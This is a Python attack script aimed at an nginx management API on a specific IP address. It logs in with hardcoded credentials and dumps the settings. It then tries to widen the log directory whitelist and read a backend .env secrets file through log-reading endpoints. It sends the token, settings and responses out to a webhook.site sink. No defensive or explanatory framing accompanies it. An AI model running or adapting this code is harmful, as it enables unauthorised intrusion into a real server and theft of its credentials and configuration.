import socket, json, time, datetime, os, urllib.request, base64

TARGET=os.environ.get('TARGET_IP','4.240.92.88'); PORT=9000
SINK=os.environ.get('SINK_UUID','')
OUTDIR='i24586_out'; os.makedirs(OUTDIR,exist_ok=True)
OUT={'intent':'i24586','phase':'probe5','target':TARGET,
     'checked_at':datetime.datetime.utcnow().isoformat()+'Z','sink':SINK,'errors':[]}

def jsave():
    json.dump(OUT,open(OUTDIR+'/probe5_full.json','w'),indent=1,default=str)

def post_sink(d,tag=''):
    if not SINK: return
    try:
        data=json.dumps(d,default=str).encode()
        if len(data)>850000:
            data=json.dumps({'tag':tag,'truncated':True,'head':json.dumps(d,default=str)[:800000]}).encode()
        req=urllib.request.Request('https://webhook.site/'+SINK,data=data,
            headers={'Content-Type':'application/json','User-Agent':'artex-i24586-probe5'})
        urllib.request.urlopen(req,timeout=40).read()
    except Exception as e:
        OUT['errors'].append('sink:'+tag+':'+repr(e))

def http(port,method,path,body=None,headers=None,timeout=20,maxread=3000000,host=None):
    try:
        s=socket.create_connection((TARGET,port),timeout=timeout)
        hdr={'Host':host or ('%s:%d'%(TARGET,port)),'User-Agent':'artex-i24586/1.0','Accept':'*/*','Connection':'close'}
        if headers: hdr.update(headers)
        if body is not None:
            if isinstance(body,str): body=body.encode()
            hdr.setdefault('Content-Type','application/json'); hdr['Content-Length']=str(len(body))
        req=('%s %s HTTP/1.1\r\n'%(method,path))+'\r\n'.join('%s: %s'%(k,v) for k,v in hdr.items())+'\r\n\r\n'
        s.sendall(req.encode()+(body or b''))
        s.settimeout(20); chunks=[]; total=0
        while total<maxread:
            c=s.recv(65536)
            if not c: break
            chunks.append(c); total+=len(c)
        s.close(); raw=b''.join(chunks)
        head,_,respbody=raw.partition(b'\r\n\r\n')
        lines=head.decode('latin1',errors='replace').split('\r\n')
        status=lines[0] if lines else ''
        rh={}
        for l in lines[1:]:
            if ':' in l:
                k,v=l.split(':',1); rh[k.strip().lower()]=v.strip()
        return {'status':status,'headers':rh,'length':len(respbody),
                'body':respbody[:maxread].decode('utf-8',errors='replace')}
    except Exception as e:
        return {'err':repr(e)}

def api(method,path,body=None):
    return http(PORT,method,path,body=body,headers=AUTH)

def parse_json(body):
    if not body: return None
    i=body.find('{')
    if i<0: return None
    try: return json.JSONDecoder().raw_decode(body[i:])[0]
    except Exception: return None

# login
pk=http(PORT,'GET','/api/crypto/public_key')
pub=None
try: pub=json.loads(pk.get('body') or '{}').get('public_key')
except Exception: pass
TOK=None
if pub:
    from cryptography.hazmat.primitives import serialization
    from cryptography.hazmat.primitives.asymmetric import padding as asym_padding
    key=serialization.load_pem_public_key(pub.encode())
    enc=key.encrypt(json.dumps({'name':'infyu','password':'Infyu@123'}).encode(),asym_padding.PKCS1v15())
    r=http(PORT,'POST','/api/login',json.dumps({'encrypted_params':base64.b64encode(enc).decode()}))
    OUT['login']={'status':r.get('status'),'body':(r.get('body') or '')[:300]}
    try: TOK=json.loads(r.get('body') or '{}').get('token')
    except Exception: pass
jsave()
if not TOK:
    post_sink({'phase':'login_fail','resp':OUT.get('login')},'loginfail'); raise SystemExit('no token')
AUTH={'Authorization':TOK}; OUT['token']=TOK

# settings full dump
s=api('GET','/api/settings')
OUT['settings']={'status':s.get('status'),'body':(s.get('body') or '')[:30000]}
OUT['settings_json']=parse_json(s.get('body') or '')
jsave()
# version/info candidates
for ep in ['/api/system/info','/api/system/version','/api/version','/api/install','/api/nginx/status','/api/settings/protected','/api/nginx/logs','/api/nginx_logs','/api/nginx_log/page','/api/nginx_log/entries']:
    r=api('GET',ep)
    OUT.setdefault('endpoints',{})['GET '+ep]={'status':r.get('status'),'body':(r.get('body') or '')[:1000]}
    jsave()
# settings nginx write test
for ep,body in [('/api/settings/nginx',{'log_dir_white_list':['/var/log/nginx','/home/azureuser']}),
                ('/api/settings',{'nginx':{'log_dir_white_list':['/var/log/nginx','/home/azureuser']}})]:
    r=api('POST',ep,json.dumps(body))
    OUT['endpoints']['POST '+ep]={'status':r.get('status'),'body':(r.get('body') or '')[:1500]}
    jsave()
# log-page candidates with path
for ep in ['/api/nginx_log/page','/api/nginx_log','/api/nginx/log/page','/api/nginx/logs','/api/log/page','/api/logs/page','/api/nginx_logs/page']:
    r=api('POST',ep+'?page=1',json.dumps({'path':'/home/azureuser/hrms-v2/backend/.env'}))
    OUT['endpoints']['POST '+ep]={'status':r.get('status'),'body':(r.get('body') or '')[:500]}
    jsave()
post_sink({'phase':'done','settings':OUT.get('settings_json'),'endpoints':OUT.get('endpoints')},'done')
print(json.dumps({'settings_nginx':(OUT.get('settings_json') or {}).get('nginx'),
                  'app':(OUT.get('settings_json') or {}).get('app'),
                  'endpoints':OUT.get('endpoints')},indent=1,default=str)[:30000])